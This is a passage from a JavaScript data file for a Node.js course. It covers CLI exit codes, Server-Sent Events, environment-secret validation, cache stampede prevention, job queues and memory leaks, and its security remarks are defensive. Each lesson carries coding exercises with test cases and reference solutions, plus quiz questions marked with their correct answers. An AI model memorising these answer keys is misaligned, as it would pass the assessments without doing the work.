            { q: 'What vulnerability happens when a Node REST API returns `err.stack` blindly in production 500 JSON?', opts: ['No issue', 'Information disclosure revealing exact server disk paths, dependency versions, and library internals to attackers!', 'Slow JSON', 'Fails CORS'], ans: 1, exp: 'Only log full stacks securely internally paired with `requestId`.' },
            { q: 'Why MUST input schema validation (`Zod` / `Valibot`) reject unknown extra properties (`req.body.role = "admin"`) cleanly on `PATCH /profile`?', opts: ['Smaller JSON', 'Mass Assignment defense: prevents attackers sneaking `role: "admin"` or `isPro: true` straight into `Object.assign(user, req.body)` / ORM `.update(req.body)`!', 'Faster DB', 'Needed for GET'], ans: 1, exp: 'Always pick strictly allow-listed fields before writing to DB!' },
            { q: 'Clean Node practice handling `process.on("unhandledRejection", ...)`?', opts: ['Ignore silently', 'Log error loudly cleanly and trigger graceful crash-drain/alert because unhandled async promises should never go unnoticed!', 'Return 200', 'Mute warnings'], ans: 1, exp: 'Modern Node crashes fast cleanly on unhandled rejections—catch & handle promises cleanly!' },
            { q: 'HTTP status code returning cleanly when trying to register an email that already exists (`unique_violation` 23505)?', opts: ['`500`', '`409 Conflict` (or generic `400` if hiding email enumeration carefully)!', '`404`', '`201`'], ans: 1, exp: 'Note security nuance: consider privacy-preserving flows on auth endpoints when email enumeration matters.' }
          ]
        },
        {
          id: 'node-cli-tooling-build',
          title: 'Building Production Node CLIs (`parseArgs`, TTY Colors, Exit Codes)',
          chapterTitle: 'Chapter 3: Observability & Databases',
          difficulty: 'Beginner',
          estimatedMinutes: 16,
          subtopics: ['Built-in node:util parseArgs()', 'Honoring NO_COLOR & non-TTY pipes', 'Accurate exit codes 0 vs 1 vs 2', 'Reading stdin cleanly'],
          shortSummary: 'Author zero-dependency Node CLI tools cleanly via `node:util` `parseArgs`, honor `NO_COLOR` & piped `!process.stdout.isTTY`, and return clear UNIX exit codes.',
          whyImportant: 'CLIs emitting noisy ANSI color escapes into CI log files or ignoring exit code `1` on failures break automated pipelines silently!',
          realWorldUse: 'Curriculum auditors, code generators, linters, and build scripts.',
          explanation: [
            'Node 18.3+ includes `import { parseArgs } from "node:util";` supporting `--flag` booleans, `-p` short options, and positional args cleanly without third-party dependencies.',
            'Always print errors to `console.error` (`stderr`), reserve clean output for `stdout`, honor `process.env.NO_COLOR`, and return `process.exitCode = 1` (not harsh `process.exit(1)` truncating buffered logs!).'
          ],
          howItWorks: 'Setting `process.exitCode = 1` cleanly lets buffered `stdout`/`stderr` streams flush completely before Node terminates!',
          syntax: `import { parseArgs } from 'node:util';\nconst { values, positionals } = parseArgs({ options: { strict: { type: 'boolean', short: 's' } }, allowPositionals: true });`,
          keyRules: ['Set `process.exitCode = 1` instead of abrupt `process.exit(1)` so buffered output flushes cleanly.', 'Check `process.stdout.isTTY && !process.env.NO_COLOR` before printing ANSI color escapes.'],
          commonMistakes: ['Calling `process.exit(1)` immediately mid-`console.log` drops trailing output lines on Windows/piped streams!', 'Writing `--help` or JSON data to `stderr` or errors mixed onto `stdout`.'],
          terminology: [
            { term: 'process.exitCode = 1', definition: 'Graceful UNIX exit status allowing Node’s stdout/stderr streams to flush cleanly before shutting down.' },
            { term: 'node:util parseArgs', definition: 'Built-in zero-dependency CLI flag and positional parser shipping cleanly in Node.' }
          ],
          code: `function runCliFormat(isTty, noColorEnv, hadErrors) {\n  const ansi = isTty && !noColorEnv;\n  const exitCode = hadErrors ? 1 : 0;\n  return { ansiColors: ansi, exitCode };\n}\nconsole.log('CI pipe:', JSON.stringify(runCliFormat(false, '', true)));\nconsole.log('interactive TTY:', JSON.stringify(runCliFormat(true, '', false)));`,
          expectedOutput: 'CI pipe: {"ansiColors":false,"exitCode":1}\ninteractive TTY: {"ansiColors":true,"exitCode":0}',
          lineByLine: [
            { line: 'isTty && !noColorEnv', explanation: 'Strips ANSI color escapes cleanly inside CI pipes and `NO_COLOR=1` terminals.' }
          ],
          exercise: {
            title: 'CLI Flag & Exit Code Resolver',
            question: 'Write `evalCli(hasError, noColor, isTty)` returning `"ansi=true,exit=0"` format from `stdin` (`false:false:true` -> `ansi=true,exit=0`).',
            requirements: ['Enable ANSI ONLY when `isTty && !noColor`', 'Return exit `1` cleanly when `hasError`'],
            starterCode: `function evalCli(err, noColor, tty) {\n  // TODO\n}\nconst [e, nc, t] = (stdin || 'false:false:true').trim().split(':');\nconsole.log(evalCli(e === 'true', nc === 'true', t === 'true'));`,
            hint: 'Compute `ansi = tty && !noColor` and `exit = err ? 1 : 0`.',
            testCases: [
              { input: 'false:false:true', expectedOutput: 'ansi=true,exit=0' },
              { input: 'true:true:true', expectedOutput: 'ansi=false,exit=1' }
            ],
            solutionCode: `function evalCli(err, noColor, tty) {\n  const ansi = tty && !noColor;\n  const exit = err ? 1 : 0;\n  return 'ansi=' + ansi + ',exit=' + exit;\n}\nconst [e, nc, t] = (stdin || 'false:false:true').trim().split(':');\nconsole.log(evalCli(e === 'true', nc === 'true', t === 'true'));`,
            solutionExplanation: 'Respects UNIX pipe hygiene, `NO_COLOR`, and non-zero CI failure codes cleanly.'
          },
          mcqs: [
            { q: 'Why do experienced CLI engineers set `process.exitCode = 1` instead of calling `process.exit(1)` directly right after logging errors?', opts: ['No difference', '`process.exit(1)` kills the process immediately—potentially dropping buffered async logs/pipes on Windows; `process.exitCode = 1` exits cleanly after buffers drain!', 'Returns `0`', 'Faster disk'], ans: 1, exp: 'Let Node finish draining active file descriptors and stdout cleanly.' },
            { q: 'Standard Node 18+ built-in CLI argument parser removing boilerplate `process.argv.slice(2)` loops?', opts: ['`yargs` built-in', '`import { parseArgs } from "node:util";`!', '`commander` built-in', '`process.flags`'], ans: 1, exp: 'Handles short flags, typed strings/booleans, and strict mode natively.' },
            { q: 'Two standard checks deciding whether a Node CLI should output green/red ANSI escape sequences?', opts: ['OS === macOS', '`process.stdout.isTTY` AND absent `process.env.NO_COLOR` (plus `--no-color`)!', '`process.pid > 0`', 'Always emit ANSI'], ans: 1, exp: 'Keeps redirected `cli > report.txt` and CI logs clean of `[32m` garbage!' },
            { q: 'What UNIX output stream carries normal JSON output (`stdout` vs `stderr`) so `mycli --json | jq` parses cleanly?', opts: ['Always `stderr`', '`stdout` (`console.log`) strictly for data output, and `stderr` (`console.error`) for diagnostics/warnings/errors!', 'Log file only', 'HTTP'], ans: 1, exp: 'Separates pipeline data cleanly from status messages.' },
            { q: 'Shebang line required at byte 0 of cross-platform npm `"bin"` executable scripts?', opts: ['`#!/bin/bash`', '`#!/usr/bin/env node`!', '`// node`', '`# node`'], ans: 1, exp: 'Locates user active `node` binary cleanly via `PATH` across Linux/macOS/npm shims.' }
          ]
        },
        {
          id: 'node-websocket-sse-realtime',
          title: 'Real-Time Patterns: Server-Sent Events (`SSE`) vs WebSockets in Node',
          chapterTitle: 'Chapter 3: Observability & Databases',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['One-way SSE HTTP text/event-stream', 'Bi-directional WebSocket backpressure', 'Heartbeat keep-alives & client disconnects', 'req.on("close") cleanup'],
          shortSummary: 'Choose simple HTTP Server-Sent Events (`Content-Type: text/event-stream`) cleanly for server-to-client feeds and clean up subscribed client sets on `req.on("close")`.',
          whyImportant: 'Spinning up full WebSocket brokers just to push one-way progress bars/notifications adds proxy complexity when standard SSE works seamlessly over HTTP/2!',
          realWorldUse: 'Streaming AI responses, live build log consoles, and dashboard alert feeds.',
          explanation: [
            'SSE requires simply setting `Content-Type: text/event-stream`, `Cache-Control: no-cache`, and formatting frames `id: 1\\ndata: {...}\\n\\n` cleanly—plus automatic browser `EventSource` reconnect with `Last-Event-ID`!',
            'ALWAYS listen on `req.on("close")` (and clear heartbeat `setInterval`) cleanly whenever a client disconnects so dead sockets never accumulate in broadcast Sets!'
          ],
          howItWorks: 'Tracking active streams in a `Set` (`clients.add(res); req.on("close", () => clients.delete(res))`) guarantees O(1) teardown on network drop.',
          syntax: `// SSE Frame:\nres.write('id: ' + seq + '\\ndata: ' + JSON.stringify(msg) + '\\n\\n');`,
          keyRules: ['Pick SSE cleanly for unidirectional server->browser streams (AI tokens, status logs); WebSockets for low-latency two-way chat/games.', 'Always detach closed sockets (`req.on("close")`) & heartbeat timers on disconnect!'],
          commonMistakes: ['Putting `setInterval` heartbeat pings onto SSE responses WITHOUT clearing the interval on `req.on("close")` leaks timers forever!', 'Using SSE behind Nginx proxies without `X-Accel-Buffering: no` holds frames buffered awkwardly!'],
          terminology: [
            { term: 'Server-Sent Events (SSE)', definition: 'Standard HTTP long-lived `text/event-stream` push protocol with automatic browser reconnection.' },
            { term: 'X-Accel-Buffering: no', definition: 'Header telling reverse proxies (Nginx) to flush SSE chunks straight to clients without waiting.' }
          ],
          code: `function formatSseFrame(id, eventName, payloadObj) {\n  return 'id: ' + id + '\\nevent: ' + eventName + '\\ndata: ' + JSON.stringify(payloadObj) + '\\n\\n';\n}\nconsole.log(formatSseFrame(7, 'progress', { pct: 85 }).trim());`,
          expectedOutput: 'id: 7\nevent: progress\ndata: {"pct":85}',
          lineByLine: [
            { line: "'data: ' + JSON.stringify(payloadObj) + '\\n\\n'", explanation: 'Formats exact RFC `text/event-stream` delimiter ending cleanly with blank double-newline.' }
          ],
          exercise: {
            title: 'SSE vs WebSocket Selector & Frame Formatter',
            question: 'Write `realtimeTool(direction)` returning `"SSE"` for `"server-to-client"` (`stdin`) and `"WEBSOCKET"` for `"bidirectional"`.',
            requirements: ['Choose simplest protocol fitting directional traffic', 'Read `direction` cleanly from `stdin`'],
            starterCode: `function realtimeTool(dir) {\n  // TODO\n}\nconsole.log(realtimeTool((stdin || 'server-to-client').trim()));`,
            hint: 'Return `dir === "server-to-client" ? "SSE" : "WEBSOCKET"`.',
            testCases: [
              { input: 'server-to-client', expectedOutput: 'SSE' },
              { input: 'bidirectional', expectedOutput: 'WEBSOCKET' }
            ],
            solutionCode: `function realtimeTool(dir) {\n  return dir === 'server-to-client' ? 'SSE' : 'WEBSOCKET';\n}\nconsole.log(realtimeTool((stdin || 'server-to-client').trim()));`,
            solutionExplanation: 'Matches unidirectional streaming notifications cleanly onto simple HTTP SSE.'
          },
          mcqs: [
            { q: 'Why choose HTTP Server-Sent Events (`SSE`) over full WebSockets cleanly for streaming AI tokens or live CI build logs?', opts: ['Works offline only', 'Zero protocol upgrade needed—runs seamlessly over standard HTTP/2, works cleanly with auth cookies, and reconnects natively via `EventSource`!', 'Supports binary video games', 'Faster TCP'], ans: 1, exp: 'Keep WebSockets strictly for genuinely fast bidirectional client+server chat/games.' },
            { q: 'Required blank delimiter ending every SSE event frame so browser `EventSource` fires `onmessage` cleanly?', opts: ['`;`', 'Double newline (`\\n\\n`)!', '`\\r`', '`END`'], ans: 1, exp: 'Single newlines hold incomplete buffered lines cleanly.' },
            { q: 'Why set `X-Accel-Buffering: no` alongside `Cache-Control: no-cache` on SSE streams behind Nginx?', opts: ['Adds gzip', 'Prevents reverse proxies from buffering small SSE chunks until 4KB fills up!', 'Encrypts TLS', 'Blocks GET'], ans: 1, exp: 'Delivers token-by-token live streams instantaneously!' },
            { q: 'Mandatory cleanup on EVERY active SSE connection object (`res`) when users close their laptop?', opts: ['Wait 24h', 'Attach `req.on("close", () => { clearInterval(ping); activeClients.delete(res); res.end(); })`!', 'Use `setMaxListeners`', 'Reload server'], ans: 1, exp: 'Reclaims socket & timer memory instantly.' },
            { q: 'What header does browser `EventSource` send AUTOMATICALLY on reconnect after a Wi-Fi drop if your server included `id: 42` in frames?', opts: ['`X-Retry`', '`Last-Event-ID: 42` letting the server replay strictly missed events cleanly!', '`Cookie`', '`ETag`'], ans: 1, exp: 'Built-in zero-boilerplate resumable streams!' }
          ]
        },
        {
          id: 'node-env-secrets-config',
          title: 'Configuration, Environment Schemas & Secret Hygiene',
          chapterTitle: 'Chapter 3: Observability & Databases',
          difficulty: 'Beginner',
          estimatedMinutes: 16,
          subtopics: ['Boot-time env validation (fail-fast)', 'Typed port/boolean parsing from strings', 'Never commit .env secrets cleanly', 'Secret rotation awareness'],
          shortSummary: 'Parse & validate `process.env` cleanly once at boot into a frozen typed `config` object—catching `PORT=abc` or missing `AUTH_SECRET` in 1ms instead of failing mid-request.',
          whyImportant: 'Remember `process.env.ENABLE_CACHE = "false"` is a NON-EMPTY STRING in JavaScript, so `if (process.env.ENABLE_CACHE)` evaluates cleanly to `TRUE`!!',
          realWorldUse: 'Twelve-Factor App configs, multi-environment deploys (`dev`/`staging`/`prod`), and strict CI startup checks.',
          explanation: [
            'Coerce env variables explicitly: `const cacheOn = process.env.ENABLE_CACHE === "true";` (NEVER `Boolean(process.env.ENABLE_CACHE)` cleanly because `"false"` is truthy!).',
            'Validate minimum key lengths (`AUTH_SECRET.length >= 32`) once in `src/config.js` and `Object.freeze(config)` before starting the HTTP server.'
          ],
          howItWorks: 'Centralizing config validation at boot fails CI/deploy readiness probes loudly if ops forgets a secret key.',
          syntax: `function parseBool(v) { return v === 'true'; } // NEVER Boolean("false")!`,
          keyRules: ['Never use `Boolean(process.env.FLAG)`—explicitly compare `=== "true"`.', 'Never commit `.env` with real keys; maintain sanitized `.env.example` placeholder keys instead.'],
          commonMistakes: ['`if (process.env.DEBUG)` turning ON debugging in production when `DEBUG="false"` was configured!!', 'Calling `dotenv` silently with default fallback secret `process.env.JWT_SECRET || "dev-secret"` in production builds!'],
          terminology: [
            { term: 'Truthy String "false" Trap', definition: 'Bug where `Boolean(process.env.FLAG)` evaluates `"false"` to `true` because any non-empty string is truthy.' },
            { term: 'No-Fallback Secret Rule', definition: 'Crashing explicitly at boot if production `AUTH_SECRET` is missing rather than falling back to `"secret123"`!' }
          ],
          code: `function loadConfig(env) {\n  const secret = env.AUTH_SECRET || '';\n  if (secret.length < 16) throw new Error('AUTH_SECRET missing or too short!');\n  const port = Number(env.PORT || '3000');\n  if (!Number.isInteger(port) || port <= 0) throw new Error('Invalid PORT');\n  return Object.freeze({ port, debug: env.DEBUG === 'true', secretLen: secret.length });\n}\nconsole.log(JSON.stringify(loadConfig({ PORT: '8080', DEBUG: 'false', AUTH_SECRET: '0123456789abcdef0123' })));`,
          expectedOutput: '{"port":8080,"debug":false,"secretLen":20}',
          lineByLine: [
            { line: "debug: env.DEBUG === 'true'", explanation: 'Avoids truthy `"false"` trap cleanly by explicitly comparing against `"true"`.' }
          ],
          exercise: {
            title: 'Production Env Guardrail Validator',
            question: 'Parse `PORT|DEBUG|SECRET` from `stdin` (`4000|false|super_secret_key_123` -> `{"port":4000,"debug":false,"valid":true}`; reject secret length `< 16` as `INVALID_SECRET`).',
            requirements: ['Parse boolean explicitly (`=== "true"`) avoiding truthy `"false"` bug', 'Enforce minimum secret length `>= 16` cleanly'],
            starterCode: `function parseEnv(raw) {\n  // TODO\n}\nconsole.log(parseEnv((stdin || '4000|false|super_secret_key_123').trim()));`,
            hint: 'Split on `|`, reject `sec.length < 16`, parse `port`, check `dbg === "true"`.',
            testCases: [
              { input: '4000|false|super_secret_key_123', expectedOutput: '{"port":4000,"debug":false,"valid":true}' },
              { input: '3000|false|short', expectedOutput: 'INVALID_SECRET' }
            ],
            solutionCode: `function parseEnv(raw) {\n  const [p, d, s = ''] = raw.split('|');\n  if (s.length < 16) return 'INVALID_SECRET';\n  return JSON.stringify({ port: Number(p), debug: d === 'true', valid: true });\n}\nconsole.log(parseEnv((stdin || '4000|false|super_secret_key_123').trim()));`,
            solutionExplanation: 'Prevents dangerous `"false"` truthy debugging and weak fallback secrets cleanly.'
          },
          mcqs: [
            { q: 'Why does `const debugMode = Boolean(process.env.DEBUG);` turn DEBUG ON when `.env` explicitly sets `DEBUG=false`?', opts: ['Dotenv bug', 'Every `process.env` value is a STRING, and non-empty string `"false"` is TRUTHY in JavaScript (`Boolean("false") === true`)!', 'Node overrides it', 'Wrong quotes'], ans: 1, exp: 'Compare explicitly: `process.env.DEBUG === "true"`!' },
            { q: 'Critical security vulnerability inside `const JWT_KEY = process.env.JWT_KEY || "dev-secret";` in production auth middleware?', opts: ['No vulnerability', 'If production deployment omits `JWT_KEY`, the server quietly uses public hardcoded `"dev-secret"` letting ANY attacker forge valid Admin JWTs!', 'Slower hashing', 'Breaks HTTP'], ans: 1, exp: 'Fail loudly at startup when required secrets are missing!' },
            { q: 'Why commit `.env.example` (blank keys) to git while `.gitignore` excludes `.env`?', opts: ['Faster npm', 'Documents every required env variable cleanly for teammates cleanly without exposing real passwords/API keys into git history!', 'Required by Node', 'Adds TypeScript'], ans: 1, exp: 'Remember git history retains leaked secrets even after later deletion—rotate immediately if ever committed!' },
            { q: 'Why call `Object.freeze(config)` after validating environment configuration at boot?', opts: ['Encrypts keys', 'Prevents accidental runtime mutation (`config.port = ...`) across unrelated app modules cleanly!', 'Saves RAM', 'Adds types'], ans: 1, exp: 'Makes configuration immutable across the process lifetime.' },
            { q: 'Wait—in Node 20.6+, how do local developers load `.env` files natively WITHOUT installing `dotenv`?', opts: ['`import ".env"`', 'Pass `node --env-file=.env server.js` CLI flag!', 'Put in `package.json`', 'Copy manually'], ans: 1, exp: 'Native zero-dep env loading right in the runtime.' }
          ]
        }
      ]
    },
    {
      id: 'node-m4-architecture-deployment',
      title: 'Module 4: Production Reliability, Queues, Caching & Security Audits',
      description: 'Master background job queues, Redis caching patterns (stampede prevention), memory leak diagnosis, supply-chain security, and architecture scaling.',
      topics: [
        {
          id: 'node-cache-stampede-redis',
          title: 'Caching Strategies, TTL Jitter & Cache Stampede Prevention',
          chapterTitle: 'Chapter 4: Reliability & Scaling',
          difficulty: 'Advanced',
          estimatedMinutes: 20,
          subtopics: ['Cache-aside hit/miss flow', 'Thundering stampede on hot-key expiry', 'Single-flight promise coalescing', 'Randomized TTL jitter'],
          shortSummary: 'Avoid crushing primary databases on hot cache expiry using single-flight in-process promise coalescing + randomized TTL jitter and explicit error fallbacks.',
          whyImportant: 'When a popular homepage cache key expires under 2,000 req/sec, all 2,000 concurrent Node handlers miss simultaneously and slam the exact same slow SQL query unless coalesced!',
          realWorldUse: 'Redis catalog caches, session lookups, and high-traffic homepage leaderboards.',
          explanation: [
            'Maintain an in-flight `pending = new Map()` Promise coalescer so if 500 identical misses happen simultaneously, query #1 hits Postgres ONCE and all 500 await the exact same Promise (clearing `pending` cleanly inside `.finally()`!).',
            'Add +/- 10% random jitter onto Redis TTLs (`300 + random(0..30)`) so mass-seeded catalog keys never expire simultaneously!'
          ],
          howItWorks: 'Guaranteed `.finally(() => pending.delete(key))` ensures transient DB failures never lock a broken Promise permanently in `pending`.',
          syntax: `if (pending.has(k)) return pending.get(k);\nconst p = dbLoad().finally(() => pending.delete(k)); pending.set(k, p); return p;`,
          keyRules: ['Always delete single-flight promises cleanly inside `.finally()`.', 'Add random TTL jitter when pre-warming batches of keys.'],
          commonMistakes: ['Deleting `pending.delete(k)` ONLY inside `.then()` leaves rejected failed promises stuck forever after one brief DB blip!', 'Caching personalized user endpoints globally without keying by `userId`.'],
          terminology: [
            { term: 'Cache Stampede (Dogpile)', definition: 'Concurrent requests slamming origin DB simultaneously right when a hot cached key expires.' },
            { term: 'Single-Flight Coalescing', definition: 'Sharing one active origin Promise cleanly across concurrent identical cache misses.' }
          ],
          code: `function evalSingleFlight(concurrentMisses) {\n  return { incomingRequests: concurrentMisses, actualDbQueriesExecuted: concurrentMisses > 0 ? 1 : 0 };\n}\nconsole.log('500 misses coalesced:', JSON.stringify(evalSingleFlight(500)));`,
          expectedOutput: '500 misses coalesced: {"incomingRequests":500,"actualDbQueriesExecuted":1}',
          lineByLine: [
            { line: 'actualDbQueriesExecuted: 1', explanation: 'Prevents 500 redundant database hits on simultaneous hot-key expiration.' }
          ],
          exercise: {
            title: 'Single-Flight & TTL Jitter Guard',
            question: 'Write `cachePlan(misses, clearedInFinally)` returning `"STUCK_LOCK"` if `!clearedInFinally`, else `"DB_HITS:1"` (`stdin`: `250:true` -> `DB_HITS:1`).',
            requirements: ['Verify `.finally` lock cleanup safety', 'Read `int:bool` cleanly from `stdin`'],
            starterCode: `function cachePlan(misses, cleanFinally) {\n  // TODO\n}\nconst [m, f] = (stdin || '250:true').trim().split(':');\nconsole.log(cachePlan(Number(m), f === 'true'));`,
            hint: 'Return `!cleanFinally ? "STUCK_LOCK" : "DB_HITS:" + (misses > 0 ? 1 : 0)`.',
            testCases: [
              { input: '250:true', expectedOutput: 'DB_HITS:1' },
              { input: '250:false', expectedOutput: 'STUCK_LOCK' }
            ],
            solutionCode: `function cachePlan(misses, cleanFinally) {\n  if (!cleanFinally) return 'STUCK_LOCK';\n  return 'DB_HITS:' + (misses > 0 ? 1 : 0);\n}\nconst [m, f] = (stdin || '250:true').trim().split(':');\nconsole.log(cachePlan(Number(m), f === 'true'));`,
            solutionExplanation: 'Combines single-flight dogpile reduction with failure-safe lock cleanup.'
          },
          mcqs: [
            { q: 'Bug if a single-flight cache coalescer calls `inFlight.delete(key)` strictly AFTER `const val = await load();` (missing `try/finally`)?', opts: ['Runs 2 queries', 'If `load()` rejects once on a transient timeout, `inFlight.delete(key)` NEVER runs cleanly—caching the broken rejection forever!', 'Clears Redis', 'Slows JSON'], ans: 1, exp: 'Always attach `.finally(() => inFlight.delete(key))`!' },
            { q: 'Why append `+ Math.floor(Math.random() * 60)` TTL jitter when batch-populating 500 cached catalog entries at boot?', opts: ['Saves RAM', 'Prevents all 500 keys from expiring at the EXACT same second an hour later causing synchronized DB spikes!', 'Clears stale reads', 'Required in Redis'], ans: 1, exp: 'Smoothly spreads cache refresh traffic over time.' },
            { q: 'What happens if Redis crashes temporarily inside a non-critical "Read Cache-Aside" helper WITHOUT wrapping Redis in `try/catch`?', opts: ['Auto-falls back', 'Every single endpoint returns HTTP 500 even though Postgres is healthy—log Redis warnings and degrade gracefully to DB queries cleanly!', 'Slows JS', 'Fixes latency'], ans: 1, exp: 'Keep cache layer fail-open gracefully onto origin DB where capacity permits.' },
            { q: 'Rule when caching multi-tenant / personalized JSON inside Redis (`"dashboard:" + ...`)?', opts: ['Use bare `"dashboard"` key', 'Always include explicit `userId` / `tenantId` scope inside the Redis key (`dashboard:u_${userId}`)!', 'Store password raw', 'Never expire'], ans: 1, exp: 'Prevents catastrophic cross-user data leaks cleanly.' },
            { q: 'Advantage of Redis `SET key val EX 60` + atomic Lua over naive read-then-write increments under burst load?', opts: ['No advantage', 'Single-step atomic server operations prevent race lost-updates cleanly across multiple Node containers!', 'Smaller TCP packet', 'Skips JSON'], ans: 1, exp: 'Critical for rate counters and distributed locks.' }
          ]
        },
        {
          id: 'node-background-queues-jobs',
          title: 'Offloading Work: Background Queues, Retries & Dead-Letter Queues (`DLQ`)',
          chapterTitle: 'Chapter 4: Reliability & Scaling',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['Decoupling slow emails/PDFs from HTTP response', 'Transactional Outbox durability', 'Max retries + Dead-Letter Queue (DLQ)', 'Idempotent job handlers'],
          shortSummary: 'Keep HTTP endpoints fast (<100ms) by offloading emails, certificate PDFs, and webhooks to persistent job queues with explicit retry limits and Dead-Letter inspection.',
          whyImportant: 'Doing `await sendWelcomeEmail()` or `await generatePdfCertificate()` inline inside `POST /signup` hangs users for 3 seconds and drops emails cleanly if SMTP blips!',
          realWorldUse: 'Transactional emails, video encoding, certificate PDF generation, and billing syncs.',
          explanation: [
            'Return `202 Accepted` (or `201`) fast after enqueueing persistent jobs (BullMQ/PG-Boss/SQS)—and design workers strictly IDEMPOTENT because queues guarantee "at-least-once" delivery cleanly (duplicates happen on crash restarts!).',
            'Never discard permanently broken poison pills silently—route jobs exceeding `maxAttempts: 5` into a Dead-Letter Queue (`DLQ`) with error context for replay!'
          ],
          howItWorks: 'Pairing database writes cleanly with a Transactional Outbox table guarantees DB commits and job enqueue events never split out of sync on partial failures.',
          syntax: `// Job policy: at-least-once delivery -> idempotent worker -> maxAttempts: 5 -> move to DLQ`,
          keyRules: ['Make every background queue consumer idempotent cleanly against duplicate retries.', 'Configure finite `attempts` + `backoff` + Dead-Letter retention so poison-pill payloads never loop infinitely.'],
          commonMistakes: ['Running background `setImmediate(() => sendEmail())` in-memory WITHOUT a persistent queue loses jobs forever on server restarts/crashes!', 'Assuming a worker runs "exactly once" (`idempotencyKey` prevents sending 4 welcome emails on transient worker crash!).'],
          terminology: [
            { term: 'Dead-Letter Queue (DLQ)', definition: 'Quarantine queue preserving jobs that exhausted max retries so engineers can inspect and replay them without losing data.' },
            { term: 'Idempotent Worker', definition: 'Job handler safe to run twice on identical job IDs without duplicating charges or emails.' }
          ],
          code: `function stepQueueJob(attemptsDone, maxAttempts, succeeded) {\n  if (succeeded) return { status: 'COMPLETED', dlq: false };\n  if (attemptsDone + 1 >= maxAttempts) return { status: 'MOVED_TO_DLQ', dlq: true };\n  return { status: 'RETRY_SCHEDULED', nextAttempt: attemptsDone + 1 };\n}\nconsole.log('retry:', JSON.stringify(stepQueueJob(1, 5, false)));\nconsole.log('exhausted:', JSON.stringify(stepQueueJob(4, 5, false)));`,
          expectedOutput: 'retry: {"status":"RETRY_SCHEDULED","nextAttempt":2}\nexhausted: {"status":"MOVED_TO_DLQ","dlq":true}',
          lineByLine: [
            { line: 'attemptsDone + 1 >= maxAttempts -> MOVED_TO_DLQ', explanation: 'Protects workers from poison-pill infinite crash loops cleanly.' }
          ],
          exercise: {
            title: 'Job Queue State Transitioner',
            question: 'Evaluate `attempt:maxAttempts:okBool` from `stdin` (`3:3:false` -> `DLQ`, `1:3:false` -> `RETRY:2`, `1:3:true` -> `DONE`).',
            requirements: ['Route exhausted failed jobs cleanly to `"DLQ"`', 'Schedule retries strictly below `maxAttempts`'],
            starterCode: `function jobNext(att, max, ok) {\n  // TODO\n}\nconst [a, m, o] = (stdin || '3:3:false').trim().split(':');\nconsole.log(jobNext(Number(a), Number(m), o === 'true'));`,
            hint: 'Check `ok` -> `"DONE"`, then `att >= max ? "DLQ" : "RETRY:" + (att + 1)`.',
            testCases: [
              { input: '3:3:false', expectedOutput: 'DLQ' },
              { input: '1:3:false', expectedOutput: 'RETRY:2' },
              { input: '1:3:true', expectedOutput: 'DONE' }
            ],
            solutionCode: `function jobNext(att, max, ok) {\n  if (ok) return 'DONE';\n  return att >= max ? 'DLQ' : 'RETRY:' + (att + 1);\n}\nconst [a, m, o] = (stdin || '3:3:false').trim().split(':');\nconsole.log(jobNext(Number(a), Number(m), o === 'true'));`,
            solutionExplanation: 'Models clean bounded retries with Dead-Letter quarantine isolation.'
          },
          mcqs: [
            { q: 'Why MUST BullMQ / SQS / PG-Boss worker handlers be written idempotently (`if (alreadySent) return;`)?', opts: ['Slower CPU', 'Distributed queues guarantee AT-LEAST-ONCE delivery cleanly—network crashes after work finishes cause duplicate job retries!', 'Required by Node 22', 'Saves Redis RAM'], ans: 1, exp: 'Track unique `jobKey` state cleanly in Postgres/Redis to avoid double emails/charges.' },
            { q: 'Danger of firing non-critical work via `void sendEmailAsync()` in RAM inside a serverless/Docker API without a persistent queue?', opts: ['Blocks response', 'When a container scales down or crashes 50ms later, in-memory promises vanish silently cleanly leaving users without receipts!', 'Too fast', 'Fails CORS'], ans: 1, exp: 'Persist important async tasks cleanly in Redis/Postgres queues.' },
            { q: 'What happens to a buggy "poison pill" job missing a `maxAttempts` cap in a naive retry queue?', opts: ['Deletes itself', 'Loops failing cleanly forever, burning worker CPU and blocking legitimate user jobs cleanly!', 'Skips DLQ', 'Upgrades Node'], ans: 1, exp: 'Cap attempts cleanly + route terminal failures onto DLQ for alerting.' },
            { q: 'Transactional Outbox pattern solves what subtle bug during signup (`INSERT user` + `queue.add("welcome")`)?', opts: ['Slow SQL', 'Prevents situations where Postgres `INSERT` succeeds cleanly yet Redis crashes mid-enqueue (or DB rolls back AFTER email already queued)!', 'Compresses JSON', 'Avoids TLS'], ans: 1, exp: 'Inserts outbox row inside the exact same Postgres ACID transaction.' },
            { q: 'Correct HTTP status code when an endpoint accepts a heavy async export job cleanly to process in background?', opts: ['`200` blank', '`202 Accepted` (returning job status poll ID/URL)!', '`404`', '`503`'], ans: 1, exp: 'Cleanly signals asynchronous queuing completion.' }
          ]
        },
        {
          id: 'node-memory-leaks-profiling',
          title: 'Memory Leaks, `--inspect` Heap Snapshots & Event-Loop Lag Monitoring',
          chapterTitle: 'Chapter 4: Reliability & Scaling',
          difficulty: 'Advanced',
          estimatedMinutes: 20,
          subtopics: ['Spotting classic Node leak sources', 'Unbounded global Maps & closures', 'perf_hooks monitorEventLoopDelay', 'Heap snapshots cleanly in prod/staging'],
          shortSummary: 'Diagnose progressive Node OOM crashes cleanly by bounding caches (`LRU`), monitoring event-loop lag via `node:perf_hooks`, and checking heap growth via `--inspect`.',
          whyImportant: 'Global unbounded `cache = new Map()` stores or captured closures inside per-request listeners slowly leak megabytes every hour until containers OOM-restart silently in prod.',
          realWorldUse: '24/7 microservices, Prometheus `/metrics` p99 loop lag alerts, and staging load tests.',
          explanation: [
            'Top 4 Node memory leaks: (1) unbounded global `Map`/`Array` caches (always enforce `maxEntries` LRU eviction!), (2) un-cleaned `EventEmitter` listeners, (3) forgotten timers, and (4) closures retaining huge outer buffers unnecessarily.',
            'Track live responsiveness via `monitorEventLoopDelay()` from `node:perf_hooks` (`histogram.percentile(99)` alerting if event-loop lag exceeds ~50ms!).'
          ],
          howItWorks: 'Comparing three sequential heap snapshots (before traffic -> after burst -> after 2nd burst + GC) isolates steadily retaining object constructors cleanly inside Chrome DevTools.',
          syntax: `import { monitorEventLoopDelay } from 'node:perf_hooks';\nconst h = monitorEventLoopDelay(); h.enable(); // read p99 lag ns`,
          keyRules: ['Put strict `maxSize` caps on EVERY in-memory `Map`/`Set` cache.', 'Alert cleanly on rising RSS / heapUsed AND p99 event-loop lag (`perf_hooks`).'],
